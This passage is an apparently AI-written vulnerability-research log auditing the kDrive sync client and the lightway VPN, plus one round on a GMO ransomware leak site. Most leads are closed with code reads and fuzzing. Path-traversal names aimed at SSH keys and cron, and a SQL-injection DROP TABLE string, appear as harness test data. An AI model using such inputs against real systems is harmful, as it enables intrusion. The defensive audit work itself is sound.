is a,failure of the instrument* — and the instrument here was a model I had registered without testing,it in the mode I needed.
,# Phase 5 — round 22: the JSON response path is validated, and the proof is an ordering proof,,## The hypothesis and its refutation condition,,> "if every extracted path/name is checked by the inconsistency checker before use, this,> hypothesis is dead",,**It is dead, and the death is clean.**,,## The counting, first,,```text,JSON entry points in libsyncengine        3,  abstractnetworkjob.cpp:801   extractJson,  backerror.cpp:33,  abstractloginjob.cpp:49,,densest sites that extract a name or path,  getfilesindirectoryjob.cpp:81-103, :117-166,  remotefilesystemobserverworker.cpp:1044-1102, :1108-1135,  searchjob.cpp:200-224, getfilessharedwithmejob.cpp:60-86   (display only),```,,## The ordering proof,,This is the part that settles it, and it is stronger than any single check:,,```text,syncpalworker.cpp:646   SyncStep::Reconciliation1  -> PlatformInconsistencyCheckerWorker,syncpalworker.cpp:657   SyncStep::Reconciliation4  -> OperationGeneratorWorker,                        SyncStep::Propagation2     -> ExecutorWorker,```,,**The checker runs before the generator that builds paths, and the executor runs last.** There is no,ordering in which an unchecked server name reaches `executorworker.cpp:340` — the only place a,filesystem path is formed — because the checker stage always precedes it.,,And the checker is not selective:,,```text,platforminconsistencycheckerworker.cpp:87-97   recurses every remote child,platforminconsistencycheckerworker.cpp:93      gate on pathChanged(),platforminconsistencycheckerworker.cpp:285-286 pathChanged = hasChangeEvent(Create) || hasChangeEvent(Move),updatetreeworker.cpp:582                       a server-side creation inserts OperationType::Create,```,,**The gate the attacker's change must pass through is exactly the gate that triggers the check.**,,## The two primitives, measured rather than read,,```text,raw [../../.ssh/authorized_keys]  normalized /home/.ssh/authorized_keys  forbidden(linux): HIT,raw [..]                          normalized /home/dsh/                  reserved: BLOCKED,raw [/etc/cron.d/pwn]             forbidden: HIT,raw [notes.txt]                   no escape, passes (correct),```,,`linuxChars == {'/', 0}` — **a `/` inside a name is rejected on Linux, not only on Windows.** And,`checkReservedNames` rejects `..` outright. **A single path segment cannot escape without one of,those two**, and both are caught.,,| claim | state |,|---|---|,| server JSON strings reach `NodeInfo` / `RemoteSnapshotItem` fields | **measured-true** |,| the JSON path bypasses the inconsistency checker | **measured-false — ordering proof** |,| the checker covers the attacker-influenced case | **measured-true — the `Create` gate is the trigger** |,| `/` inside a name is caught on Linux | **measured-true — harness HIT** |,| `..` as a name is caught | **measured-true — harness BLOCKED** |,| a single segment can escape the sync root | **measured-false** |,,## The residual, which is a hardening note and not a finding,,`executorworker.cpp:340` builds `localPath() / node->getPath()` **with no lexical containment,assert of its own.** The safety rests entirely on upstream validation. Nothing today reaches it,with a multi-segment name — **but nothing local stops a future refactor either.**,,**That is worth saying to the maintainers and worth zero dollars.** It goes in the same box as the,credential underflow from round 7.,,## What the round cost and what it bought,,One delegated audit, and the JSON half of the response surface is now **closed with an ordering,proof rather than an absence of evidence.** Two independent audits — CSV in rounds 12-20, JSON in,round 22 — now agree with each other: **there is one validation gate and both paths go through it.**
,# Phase 5 — round 23: two claims from the delegated IPC audit, both refuted by reading the genuine source,,## Claim 1: "the tree is not the shipped code" — **false**,,```text,$ cd _kd && git remote -v,origin  https://github.com/Infomaniak/desktop-kDrive.git (fetch),$ git rev-parse HEAD,57c3060d58447b4aff891e4925ac6faec8f7b955,$ git log -1,57c3060 2026-10-27 feat(v3-backend-api): Merge pull request #1911 from Infomaniak/feature/migration-to-v3-backend-api,$ git ls-files --error-unmatch src/server/comm/securecontextsingleton.cpp,src/server/comm/securecontextsingleton.cpp   (tracked),```,,**The clone is genuine, at a specific commit, and `securecontextsingleton.cpp` is a tracked file in it.**,The delegated agent fetched `raw.githubusercontent.com/.../master/...` , got a 404, and concluded the,file was absent upstream. **The default branch is not `master`.** A 404 from a guessed URL is not,evidence about a repository.,,## Claim 2: "the daemon's GUI channel has no authentication" — **false**,,The greps it ran:,,```text,peerCredentials | SO_PEERCRED | getuid | isTrusted | token | nonce   ->  0 hits,```,,**All six are the wrong names.** What the channel actually does, from `socketcommserver.cpp:301-412`:,,```cpp,_serverSocket.bind(SocketAddress("127.0.0.1", "0"), true, true);   // :306  loopback, ephemeral,Poco::Net::SecureStreamSocket secureSocket(socket);               // :353  TLS,handshakeDone = secureSocket.completeHandshake() == 1;            // :356,if (!handshakeDone) { secureSocket.close(); continue; }           // :362  rejected,```,,and the context it uses, `securecontextsingleton.cpp:61-87`:,,```cpp,Poco::Net::Context::Ptr ctx = new Poco::Net::Context(,    Poco::Net::Context::TLS_SERVER_USE, "", "", "",,    Poco::Net::Context::VERIFY_STRICT);          // :73  client certificate required,ctx->addCertificateAuthority(clientCert);        // :84  the client cert is the trust anchor,```,,**`VERIFY_STRICT` on `TLS_SERVER_USE` means the peer must present a certificate signed by the,pinned client certificate.** A process without that private key cannot finish the handshake, and,`completeHandshake()` returns 0, and the connection is closed at `:364`.,,**And the material is per-run and ephemeral:** `selfsignedcert.cpp:149-178` generates fresh certs,and stores them in the **OS keychain**, and `socketcommserver.cpp:371-380` deletes server cert,,client cert and client key from the keychain immediately after the handshake in release builds.,,## Why the delegated measurement missed it,,The agent reproduced `bind("127.0.0.1","0")` + `listen()` + `acceptConnection()` in its own harness,and connected as uid 65534. **That harness contains no TLS at all.** It measured plain TCP against,plain TCP — **it proved that a TCP port is reachable, which no one disputed, and nothing about the,daemon.**,,| claim | state |,|---|---|,| the transport is loopback TCP with an ephemeral port | **measured-true — :306** |,| any local user can open a TCP connection to that port | **measured-true — and irrelevant** |,| the channel requires mutual TLS with a pinned client certificate | **measured-true — :353-369, :73-84** |,| an unauthenticated peer can reach a request handler | **measured-false — the handshake gate precedes the channel** |,| the client key is world-readable | **measured-false — OS keychain, deleted after handshake** |,| a non-GUI local process can drive `SYNC_ADD` | **measured-false** |,,## Lesson 36 (recurrence 2 of lesson 34),,**The absence of a name is not the absence of a mechanism, and this time the name was a whole,category.** The agent searched for six credential-checking identifiers and none matched, and it,concluded there was no authentication. **The authentication was TLS, which does not use any of,those identifiers.**,,**The countermeasure needs sharpening from lesson 34:** when a security property is claimed absent,,list the *ways it could be implemented* and check each, not the ways you expect it to be spelled.
,# Phase 5 — round 24: the CsvIndex UB and the updater, both closed as non-findings,,## 1. The `CsvIndex` out-of-range value,,**Verdict: real undefined behaviour, no source-level memory access, not a finding.**,,```text,every use of state.index in the file:,  updateRemoteSnapshotItem's switch      has an explicit default: that ignores extra columns,  if (state.index < CsvIndexEnd - 1)     comparison only,  if (state.index != CsvIndexName)       comparison only — and it becomes TRUE when out of range,```,,**No enum-indexed array, no pointer arithmetic, no size computation from the enum.** The one,behavioural consequence found: at an out-of-range index a `"` in a later column makes the quote,guard return early, which discards the rest of the row while keeping the first nine fields — **and,the item is still accepted with error=false, ignore=false.**,,**That is a real behavioural difference, and it is not an attack**: the row comes from the server,,which already chooses every field the client stores.,,| claim | state |,|---|---|,| a row with more than 9 columns stores an out-of-range `CsvIndex` | **measured-true — UBSan, 5 sites** |,| the enum is used to index memory anywhere | **measured-false** |,| the switch has a `default:` | **measured-true — lines 45-133** |,| a quote in a 10th-or-later column truncates the row but still accepts the item | **measured-true** |,| the shipped binary miscompiles this into something exploitable | **unmeasured, and not assertable** |,,**The honest statement to the maintainers: an enum that can hold a value outside its enumeration,is UB; add a bounds check in `incrementCsvIndex`.** Worth a line of their time, worth $0.,,## 2. The updater,,**Verdict: the install path is gated on two independent checks; no bypass found.**,,```text,Windows  .sha256 sidecar             checksumverifier.cpp:34-37, 61-85,         Authenticode + subject      digitalsignaturechecker_win.cpp:45-64,         six production call sites, every return value tested,                                    windowsupdater.cpp:59,64, 87,92, 168,173,macOS    Sparkle, Ed25519 key pinned in the bundle,                                    MacOSXBundleInfo.plist.in:45-48  SUPublicEDKey,Linux    automatic updater is a no-op,                                    linuxupdater.h:28,```,,**The Windows sidecar is fetched over the same transport as the artifact**, so it is not an,independent trust anchor — **but the Authenticode check is**, and it runs after the checksum.,**A compromised CDN alone cannot install a binary.**,,**The recovery updater** (the tool used when kDrive crashes on startup) is checksum-gated on all,three platforms and never executes its own download: `osupdater_linux.cpp:64-89` returns false,before opening the folder, `osupdater_mac.cpp:92-110` returns before deleting the app. **That path,has the same weakness — a sidecar over the same transport — and the same absence of a bypass.**,,| claim | state |,|---|---|,| every Windows checksum and signature result is tested before install | **measured-true — six call sites** |,| a failed check still reaches install | **measured-false** |,| the macOS key is pinned in the bundle | **measured-true** |,| the sidecar is an independent trust anchor | **measured-false — same transport** |,| a network attacker without the signing key can install a binary | **measured-false on Windows (Authenticode)** |,| the macOS Sparkle verification itself is in scope to audit | **measured-false — third-party framework** |,,## 3. An orchestration defect worth recording,,**The delegated agent could not reach the lab at all.** It reported SSH rejected `_lab_key` for,loose permissions and that its Python lacked `paramiko`, so it audited by reading only and said so.,,**That is my defect, not its.** The working interpreter is,`C:\Users\IH\AppData\Local\Programs\Python\Python313\python.exe` with paramiko 5.1.0 — **my own,runs use it, and I never told the agents which interpreter to use.** Every brief from round 25,carries that path explicitly.

## Round 25, first result: log injection exists in the formatter and has no consumer

**Refutation condition: if the formatter escapes or strips newlines, and no filename derives from
server data, this hypothesis is dead.**

**Half of it survived and the other half killed it.**

```text
formatter      log4cplus PatternLayout writes %m verbatim; a mirrored CustomLogStream
               forwards std::string unchanged - bytes measured: 0x0a survives
sink           getfilessharedwithmejob.cpp:67 takes `name` straight from the server JSON and
               logs it through Utility::formatSyncName (utility.cpp:732) unescaped
path influence no log or archive filename is derived from server data - measured-false
```

So a server-chosen file name **can** put a newline and an escape sequence into the client log.

## Why that is not a finding

The decisive measurement is not the formatter, it is the consumer:

```text
$ cd ~/kd && grep -rn "readLog|parseLog|logFile()" src/ --include=*.cpp
(no output)
```

**Nothing in kDrive reads its own log.** The only thing that happens to a log file is
UTILITY_SEND_LOG_TO_SUPPORT (guijobs/utilitysendlogtosupportjob.cpp:34, appserver.cpp:2451), which
archives and uploads it.

| claim | state |
|---|---|
| the formatter writes an embedded newline verbatim | **measured-true, byte level** |
| a server-supplied name reaches a log line unescaped | **measured-true** |
| any component parses the log | **measured-false** |
| a forged entry changes a program decision | **measured-false - no parser exists** |
| an operator reading a support archive could be misled | **plausible, and worth zero** |

**Impact requires a consumer. There is none.** This goes in the hardening box beside the credential
underflow and the missing containment assert.

# Phase 5 — round 26: three audits closed, and one live lead with a concrete mechanism

## Closed: SQLite (delegated)

```text
33 named prepared requests, all parameterised (?1..?14)
56 placeholders, 68 queryBindValue, 0 .arg() in src/libsyncengine/db
only non-macro literal: syncdb.cpp:63-68 SQLITE_MASTER replace(), values hard-coded 'node'/'table'
empirical replay, hostile bound name "<SQLI'; DROP TABLE node; --" -> 0 rows, table intact
```

**No server-controlled value reaches statement text. Dead.** Residual deferred: DB name -> filesystem path,
which needs its own measurement.

## Closed: wolfssl-rs FFI (delegated)

```text
wolfssl 8.1.0 from the cargo registry (NOT a separate clone: ~/lw is the lightway monorepo)
117 unsafe hits; only 3 sites build a slice from a pointer:
  ssl.rs:927 io_recv_shim, ssl.rs:965 io_send_shim   - length supplied BY wolfSSL
  ssl.rs:1333 tls13_secret_cb                        - key-schedule length, debug feature only
Send/Sync: Aes256Gcm is Sync but every FFI-touching method is &mut self (aes256.rs:129,178,220,262)
```

**Every length handed to C is a checked slice length, a constant, or wolfSSL's own value. Dead.**

## Closed: log injection (mine)

Formatter writes an embedded newline verbatim, and `getfilessharedwithmejob.cpp:67` feeds a server name
into a log line unescaped — **but `grep -rn "readLog|parseLog|logFile()" src/` returns nothing.**
No consumer, no impact.

## Live lead: `setBypassCheck` is set from a change-event condition

`executorworker.cpp:1257-1261`:

```cpp
// If affected node has both create and delete events (node deleted and re-created with same name), then do not check
job->setBypassCheck((syncOp->affectedNode()->hasChangeEvent(OperationType::Create) &&
                     syncOp->affectedNode()->hasChangeEvent(OperationType::Delete)) ||
                    syncOp->affectedNode()->isSharedFolder() ||
                    (syncOp->conflict().type() != ConflictType::None && isDehydratedPlaceholder));
```

And what bypass skips, in `synclocaldeletejob.cpp:122-125`:

```cpp
ExitInfo SyncLocalDeleteJob::canRun() {
    if (bypassCheck()) { return ExitCode::Ok; }        // <- everything below is skipped
```

**`canRun` is the only place that establishes, via `ItemsExistJob` on `_remoteNodeId` and
`checkIfRemoteFileHasBeenMoved()`, that the local target still corresponds to the node the server
claims to have deleted.** With bypass set, the job proceeds to delete `absoluteLocalFilePath` with
no identity check at all.

`blacklistpropagator.cpp:247-248` does the same thing unconditionally:

```cpp
SyncLocalDeleteJob job(_syncPal, localPath, liteSyncActivated, remoteNodeId);
job.setBypassCheck(true);
```

## Refutation condition for the next measurement

> **if a node cannot be made to carry both `OperationType::Create` and `OperationType::Delete`
> from a server-controlled listing, the bypass condition is unreachable and this lead is dead.**

| claim | state |
|---|---|
| `bypassCheck` skips the entire `canRun` body including the remote-identity query | **measured-true — :123-125** |
| the bypass is set when the affected node has both Create and Delete events | **measured-true — :1258-1259** |
| the blacklist propagator always sets the bypass | **measured-true — :248** |
| a server-controlled listing can produce a node with both events | **unmeasured — the refutation condition** |
| the resulting delete can hit a file belonging to a different node | **unmeasured** |

**This is the first mechanism in 26 rounds where an attacker-influenced value (a server listing) is
plausibly the *cause* of a check being skipped rather than merely the content being checked.**

## Round 27: the first disjunct is dead, twice over

**Refutation condition: "if no path attaches Create and Delete to one node, the bypass condition is
dead."** → **measured-false, two independent ways.**

**Way 1 — construction.** A remote listing that drops id X and adds a new id Y at X's old path does
not merge them: Delete X lands on the existing node X (`updatetreeworker.cpp:201-207`), while
`getOrCreateNodeFromPath` **explicitly skips a same-name directory already marked Delete** and
builds a separate node for Y (`:1037-1070`). Same-path Create/Delete coalescing exists only for the
**local** side (`:425-449`).

**Way 2 — a hard rejection.** Even if both were attached, the tree would not survive:

```cpp
// updatetreeworker.cpp:1282-1293
bool UpdateTreeWorker::checkOperationTypes(const std::shared_ptr<Node> node) {
    for (const auto type: {OperationType::Create, OperationType::Delete}) {
        if (node->hasChangeEvent(type) && (node->changeEvents() | type) != type) {
            ... integrityCheckFailureMsg ...
            return false;
        }
    }
    return true;
}
```

**A node holding Create *and* Delete fails that loop on its first iteration.** `insertChangeEvent`
is a bitwise OR (`node.cpp:123-125`), so the bits are representable — **but the tree refuses to
emit a node that has them together.**

| claim | state |
|---|---|
| the bypass predicate's first disjunct is unreachable from a remote listing | **measured-false — it is unreachable** |
| a node with Create+Delete is rejected by the tree | **measured-true — :1284** |
| `insertChangeEvent` can set both bits | **measured-true — bitwise OR** |
| the bypass can still fire via `isSharedFolder()` | **unmeasured — next** |
| the bypass can still fire via `conflict != None && isDehydratedPlaceholder` | **unmeasured — next, and needs lite sync** |

**Two of three disjuncts remain. The first one — the one the comment names — is gone.**

# Phase 4 — round 22: the leak site, measured as far as the boundary allows

YG asked whether the leak site itself is worth investigating. **This round measures that question
instead of answering it from intuition.**

## Refutation condition, written first

> "if the leak site's infrastructure can be characterised without contacting it, the question has a
> usable answer; if the only entry point is a visit, it does not"

## What was checked, and what each check returned

| source | result |
|---|---|
| `joshhighet/ransomwatch` `posts.json` | **capped at 200,000 chars, content reached only 2022** — `gmo`/`onamae` not found, and **that absence is unmeasured, not false** |
| `ransomware.live` front page, 401,354 bytes, complete | `GMO` −1, `onamae` −1, `お名前` −1, `Desktop Cloud` −1 |
| `api.ransomware.live/v2/recentvictims` | 404 — endpoint gone; the `application/json` route is also unavailable through this fetcher |
| `security-next.com` front page | **hit** — headline: 「GMO「デスクトップクラウド」で侵害 - 利用者から金融口座の不正操作報告」, and separately 「GMOに身代金要求」 |
| `scan.netsecurity.ne.jp` front page | **hit** — 「お名前.com デスクトップクラウド」に不正アクセス、見舞金として一律5,000円 |
| `onamae.com/desktopcloud/` | **404** — the product page is gone, consistent with report 1's service suspension |

**Not one of these names a leak-site domain.** The incident is reported; the site is not.

## The two halves, separated

**Content — excluded, and not for reasons of taste.** GMO states in report 10 and report 12:

> 当該サイトにアクセスした方の情報は、攻撃者に取得されていることを確認しています。

**A visit makes the visitor a victim, and the payload of the visit is other victims' personal data.**
Both halves of that are disqualifying, and the first one is disqualifying on YG's behalf, not the
programme's.

**Infrastructure — legitimate, and currently unaddressable.** Passive characterisation (certificate
transparency, passive DNS, ASN, historical scans) needs one input: **the domain**. Without it there
is nothing to characterise.

## The measurement that decides the question

```text
public attribution of this incident to a named group      not found in 2 trackers, 2 news front pages
leak-site domain named in any of those sources            no
statements from the victim naming the site                no (and it would defeat their own request)
routes to the domain that do not involve visiting it       none identified
```

**So the leak site is presently unmeasurable inside this project's boundary.** That is a result,
not a reluctance: the only entry point that exists is the one that makes YG a victim.

## What the same reading did turn up, which is measurable

`security-next.com` carries a detail the GMO advisories do not: **users reported unauthorised
operations on financial accounts.** That matches the compensation tier of 15,000 yen for account
credentials, and it points at the client rather than at a web endpoint:

| observation | source |
|---|---|
| service suspended, product page now 404 | onamae.com, report 1 |
| customer PCs collected nationwide and analysed for malware | reports 10, 12 |
| users report unauthorised financial-account operations | security-next.com |
| 15,000 yen tier for account IDs and passwords | report 12 |

**A distributed desktop client that may have delivered malware, or may itself be the weakness, is
in this project's lane.** It is a binary, it is (or was) publicly downloadable, and static analysis
of a shipped client is ordinary work.

| claim | state |
|---|---|
| the leak site is not publicly attributed or named yet | **measured across four sources** |
| its infrastructure can be studied without visiting it | **FALSE today — the domain is unknown** |
| its content can be studied safely | **FALSE — visiting harvests the visitor** |
| the incident involved client-side compromise | **unmeasured — inferred from three separate statements, not proven** |
| GMO runs a vulnerability bounty that would cover its client | **unmeasured — no such programme found yet** |

## Round 28: the blacklist-delete lead is dead, and the reason is that two sets are not one set

**Refutation condition: "if the deleted path always names the node the checker blacklisted, and that
node has no legitimate local file, it is a no-op."** → **dead, but not for the reason I expected.**

## The structural finding

There are **two different blacklist sets**, and they are disjoint by design:

```text
PlatformInconsistencyCheckerWorker
  blacklistNode (:153-180)
    -> _syncPal->blacklistTemporarily(:161, :164)
      -> TmpBlacklistManager::blacklistItem (tmpblacklistmanager.cpp:65-89)
        -> insertInBlacklist (:182-191) -> SyncNodeCache::update(TmpLocalBlacklist / TmpRemoteBlacklist)

BlacklistPropagator
  for (auto &remoteNodeId : blackList)  (:79)   <- SyncNodeType::BlackList
```

and `syncpalworker.cpp:253-263` **explicitly subtracts** `TmpRemoteBlacklist` from `BlackList` before
propagation, with the comment "Remove temporary blacklisted nodes from the list of blacklisted nodes".

**So `ForbiddenChar`, `ReservedName`, `NameLength`, `ForbiddenCharEndWithSpace` and
`ForbiddenCharOnlySpaces` never reach the propagator at all.** The propagator only serves the user's
own selective-sync exclusions (`appserver.cpp:1930` `BLACKLISTED_NODE_SETLIST`,
`nodecreatemissingfoldersjob.cpp:133`, persisted in the `syncnode` table).

## And the path is the local name, not the server name

```text
localPath = syncDb()->path(dbId, ...)        blacklistpropagator.cpp:191
SyncDb::path  concatenates nameLocal of the node and its ancestors
                                             syncdb.cpp:1331-1372 (nameLocal at :1356-1372)
```

**The deleted file is the local copy of a node the *user* excluded, at that node's own DB path.**
The server's rejected name never becomes the path.

## One claim I had overstated

I wrote in round 26 that the propagator deletes "with no checks at all." **That is wrong.**
`blacklistpropagator.cpp:207-230` checks existence first, including an `AccessDenied` branch at
:211-219. What `setBypassCheck(true)` removes is `SyncLocalDeleteJob::canRun`'s four guards
(`synclocaldeletejob.cpp:128-139`, `:141-144`, `:147-155`, `:160`) — **not every check upstream.**

| claim | state |
|---|---|
| the propagator's path is the node's DB local name chain | **measured-true** |
| PICH inconsistency types reach this propagator | **measured-false — different set** |
| the two blacklist sets are subtracted from each other before propagation | **measured-true — syncpalworker.cpp:253-263** |
| the deleted path can be the server's rejected name | **measured-false** |
| the propagator performs no existence check | **measured-false — I overstated this in round 26** |
| a server rename to a forbidden name deletes the legitimate local file | **measured-false — the chain does not exist** |

**Third lead in three rounds to die on structure rather than on a missing check.** The pattern in
this codebase is consistent: the checks are there, and where they are not, the code path that would
need them is not reachable.

## Round 29: the coverage ledger, counted rather than felt

```text
src/libsyncengine/    42,835   parsers read; reconciliation/propagation read selectively
src/gui/              30,849   never opened
src/server/           30,469   IPC, updater, GUI jobs — IPC and updater read
src/libcommonserver/  13,406   io/utility read where needed
src/libcommon/        11,748   types read
src/libparms/          4,616   never opened
src/manualupdater/     1,736   read (checksum gate)
src/libcommongui/      1,605   never opened
src/common/              522   never opened
TOTAL                137,828
```

**What 29 rounds have actually covered**: the CSV listing parser (260 lines), the JSON translators
(3 entry points), the auth/version constants, the conflict comparator, the platform inconsistency
checker, the GUI/daemon channel, the updater, the SQLite layer, the blacklist propagator, and the
executor's delete path. **Roughly 6,000 lines read carefully out of 137,828 — 4.3%.**

**That number is the honest answer to "is the target exhausted?" It is not.** The difference from
round 1 is that the four surfaces most likely to pay have now been closed with proofs, and the
remaining 95% is principally **decision logic**, not parsing.

## Why decision logic is the right next target

Every parser in this codebase was written defensively. Every parser that could be fuzzed was fuzzed
and held. **The failures found so far (2 of 2) were logic, not memory**: an unchecked subtraction
and a missing field copy. Logic errors do not crash, so no fuzzer will find them, and they are the
class this codebase is least protected against.

## Round 30: the replay window is dead, with arithmetic rather than prose

**Refutation condition: "if a forged packet cannot change window state, and every counter case
behaves as RFC 6479 prescribes, this lead is dead."** → **dead.**

```text
WINDOW_SIZE = 128 * 64 = 8192
would_reject  replay_window.rs:43      preview, &self - cannot mutate
commit        replay_window.rs:57      &mut self, called only after AEAD open
```

| counter case | behaviour | evidence |
|---|---|---|
| 0 | rejected outright | :44-46 |
| exactly +8192 | passes preview; commit clears the bitmap, sets high, marks the bit | :47-48, :62-79 |
| more than +8192 | same path | :62-66 |
| far in the past (age >= W) | rejected | :50-51 |
| `u64::MAX` | safe — `diff` computed from high, `saturating_sub` in the clear path | :69 |
| repeated counter | first authenticated commit marks the bit; repeat rejected at :53 and re-checked at :58-60 |

**The ordering that matters, confirmed in the session:**

```text
session.rs:391-400   would_reject   (read-only preview)
session.rs:408-422   aead.open      (authentication)
session.rs:425-431   commit         (only on success)
```

**A forged packet can make the peer do AEAD work and then be rejected; it cannot advance the
window.** The comment at :40-42 says exactly this and the code honours it.

**And it was measured, not only read:** `cargo test -p lightway-expresslane replay_window` → **8 passed,
0 failed**, including a 5 × 100,000 differential run against a frozen reference implementation.

| claim | state |
|---|---|
| an unauthenticated packet mutates window state | **measured-false** |
| duplicate counters are accepted twice | **measured-false** |
| max / exact-window / large-jump arithmetic is correct | **measured-true — including a differential test** |
| a case-by-case printed harness was built | **unmeasured — the harness was the crate's own tests** |

**Fifth consecutive lead to die on structure, and the first to die with a differential test rather
than an argument.**

## Round 30, second result: the other two bypass disjuncts are exhausted too

**Refutation condition: "if `isSharedFolder()` is a server-unsettable local property, and the third
disjunct needs a VFS mode that is off by default, the bypass is unreachable."** → **half-refuted, and
the surviving half crosses no boundary.**

## `isSharedFolder()` is derived, not stored

```cpp
// node.cpp:236-241
Node::isSharedFolder() -> _parentNode->isRoot() && _name == Utility::sharedFolderName()
// utility.cpp:506-509 -> literal "Shared", untranslated
// grep setIsSharedFolder in src/libsyncengine -> 0 hits: there is no setter
```

**So the server cannot set a flag — but it can choose a NAME.** `apitranslator.cpp:145-159`
classifies a root-level listing entry as the shared folder **purely because `NodeInfo::name()`
equals `"Shared"`**. A server that returns an entry named `Shared` at the sync root makes that node
count as a shared folder.

**What that buys: the bypass is set, so `SyncLocalDeleteJob::canRun`'s four preconditions are
skipped** — local-path existence, non-empty remote id, `ItemsExistJob`, `checkIfRemoteFileHasBeenMoved`.

**What it does not buy:**

| | |
|---|---|
| the delete target path | `syncPal->localPath() / syncOp->nodePath(Local)` — local tree, not the server name (`executorworker.cpp:1219-1220`) |
| a different node's file | not reachable: the path is that node's own |
| a trust boundary | none crossed |

## The third disjunct is structurally unreachable on Linux

```text
isDehydratedPlaceholder computed only if  targetSide()==Local && vfsMode()!=Off && node is File
                                           executorworker.cpp:1222-1231
VFS plugin built only for MSVC/APPLE        server/vfs/CMakeLists.txt:3-7
bestAvailableVfsMode() -> Off on Linux     vfs.cpp:327-335
default in ParmsDb is Off                  sync.h:126
```

**No VFS plugin exists for Linux, so the disjunct cannot fire there.** (Windows and macOS builds
would need their own measurement; this project has no such build.)

| claim | state |
|---|---|
| `isSharedFolder` has a server-settable flag | **measured-false** |
| a server-chosen root name `Shared` makes a node count as shared | **measured-true** |
| that skips four delete-job preconditions | **measured-true** |
| it changes the delete target or reaches another node's file | **measured-false** |
| the third disjunct can fire on Linux | **measured-false — no VFS plugin** |
| the third disjunct on Windows/macOS | **unmeasured — no build here** |

**The whole `setBypassCheck` thread is now closed: disjunct 1 unreachable by construction and by an
integrity check, disjunct 2 reachable but harmless, disjunct 3 unreachable on the only platform
this project can build.**

## Round 31: ExpressLane fuzzed — 12.6 million runs, no crash, and a positive control that matters

**Refutation condition: "if 300 s of fuzzing produces no crash and the corpus stabilises, this parser
is as defensible as the wire parsers and the lead is dead."** → **dead.**

```text
runs          12,644,588 in 301 s      ~42,000 exec/s
coverage      331 edges / 906 features
corpus        109 entries / 9,750 B; stabilised at cov 331 by run #304,448 and
              never moved for the following 12.3 million runs
crashes       0        artifacts/session: empty
llvm-cov      try_from_wire executed 312x, 45 successes (buf.advance + Ok),
              116 AEAD failures, 51 replay previews, both InsufficientData guards hit
```

**No shim was needed.** Every symbol was already `pub` (`ExpresslaneSession::new`, `update_peer_key`,
`ExpresslaneKey`, and the `ExpresslaneAead` trait, so the harness supplies its own backend).
**lightway-expresslane is unmodified — unlike the earlier auth target, nothing has to be disclosed.**

## The positive control is the part worth keeping

A fuzzer that only ever reaches the error paths proves nothing about the success path. The harness
therefore had a second mode that builds a genuinely authenticated frame through the crate's own
`encrypt_into`, mutating `data_len` when useful. **103 of 108 corpus inputs reach that mode.**

```text
valid frame                    -> Ok, buf 56 -> 0
same frame again               -> Replayed, buf unchanged
39 bytes                       -> InsufficientData
data_len=65200 vs 56-byte buf  -> InsufficientData
data_len=0                     -> AuthFailed
foreign session_id             -> AuthFailed
forged tag                     -> AuthFailed
counter 0                      -> Replayed before crypto
MAX, MAX-8191, MAX-8192        -> Ok, Ok, Replayed
valid frame + 64 bytes junk    -> Ok, 64 bytes left
all 3 versions x all 65,536 data_len values = 196,608 trials -> 0 panics
```

| claim | state |
|---|---|
| `try_from_wire` survives 12.6M fuzzed inputs under ASan/UBSan | **measured** |
| the success path is exercised, not only the rejections | **measured — 45 successes, 103/108 corpus inputs in mode B** |
| the length arithmetic holds for every `data_len` at every version | **measured — 196,608 trials, 0 panics** |
| a leftover-bytes or advance-on-failure bug exists | **measured-false — buf advanced only on success** |
| the concurrency window between `would_reject` and `commit` | **unmeasured, and yields a dropped packet at worst** |

## Where that leaves lightway

```text
wire/            12 parsers, all reached via Frame::try_from_wire   fuzzed, closed
auth             AuthMethod                                         fuzzed, closed
expresslane      try_from_wire, 40-byte header                     fuzzed, closed now
replay window    RFC 6479                                           read + differential tests, closed
fragment map     peer DataFrag                                      unread
dplpmtud         ACK-driven, no byte parser                         not a parser
keyshare         enum only, DH lives in the TLS backend             closed
```

**Every peer-byte parser in lightway has now been fuzzed or read. One structural surface remains
unread: `connection/fragment_map.rs` (596 lines), which consumes peer DataFrag bytes.**

## Round 32: fragment_map — no out-of-bounds, and the one unbounded dimension is the class the rules forbid

**Refutation condition: "if every offset/length is bounds-checked against a declared total and there is
a cap on fragment count, this lead is dead."** → **the condition does not hold, and the lead still
produces nothing reportable.**

## What is genuinely absent

```text
DataFrag has NO total-size field            wire/data_frag.rs:30-35
no per-ID fragment-count cap                fragment_map.rs:87, :113 (Vec push/insert)
merge checks adjacency only, not bounds     fragment_map.rs:177-186
only an LRU cap on packet IDs                :20, :23-26 (4096)
```

## What is genuinely present

```text
overlap rejected before insert or merge     fragment_map.rs:77-80
zero-length payload rejected                :70-72 (Empty), entry discarded :33-42
offset is 13 bits << 3, so max 65528       wire/data_frag.rs:42-44, :62-65
payload length is u16, so max 65535        wire/data_frag.rs:109-125
end = offset + len in usize, max ~131k     :140-141, fragment_map.rs:165-167
```

**On 64-bit, `offset + len` cannot overflow: the largest possible sum is 131,063.** There is no index
into a fixed buffer, so no out-of-bounds read or write exists to find.

## The one thing that is unbounded — and why it is not a finding

A peer can accumulate disjoint fragments whose count grows with its own chosen placements. **That is
unbounded memory growth, which is a denial-of-service claim.**

```text
ExpressVPN programme rules: DoS testing strictly forbidden
the project's own lab rule: no DoS testing
```

**So the only surviving dimension of this lead is the one class I am not allowed to test and the
programme does not pay for.** I am not going to dress a memory-growth observation up as a
vulnerability to make the round look productive.

| claim | state |
|---|---|
| a declared total size is checked | **measured-false — there is no total field** |
| fragment count per ID is capped | **measured-false** |
| overlapping fragments corrupt each other | **measured-false — rejected at :77-80** |
| `offset + len` can overflow | **measured-false on 64-bit — max 131,063** |
| an out-of-bounds read or write exists | **measured-false — there is no fixed-buffer index** |
| memory growth is unbounded by peer choice | **measured-true — and it is DoS, which is out of scope** |
| runtime probe | **unmeasured — the agent ran `cargo`, not `~/.cargo/bin/cargo`; status 127** |

## Orchestration defect, second instance

**Same shape as the Python interpreter problem in round 24**: the agent used `cargo` and got
`command not found`, because the toolchain is at `~/.cargo/bin/cargo`. It reported the failure honestly
and marked the probe unmeasured rather than guessing. **The brief should have named the binary, as the
later briefs name the interpreter.**

## Where lightway now stands

```text
every peer-byte parser        fuzzed or read
replay window                 read + differential tests
fragment map                  read; no OOB; growth is DoS, out of scope
dplpmtud                      ACK-driven, no parser
keyshare                      enum only; DH in the TLS backend
```

**The peer-controlled surface of lightway is now exhausted at the level this project can measure.**
The remaining risk in lightway is memory growth, and the programme forbids the test that would
characterise it.

## Round 33: the move destination — a real race, and why no server can win it

**Refutation condition: "if every move destination is proven free by `checkIfPathExistsWithSameNodeId`
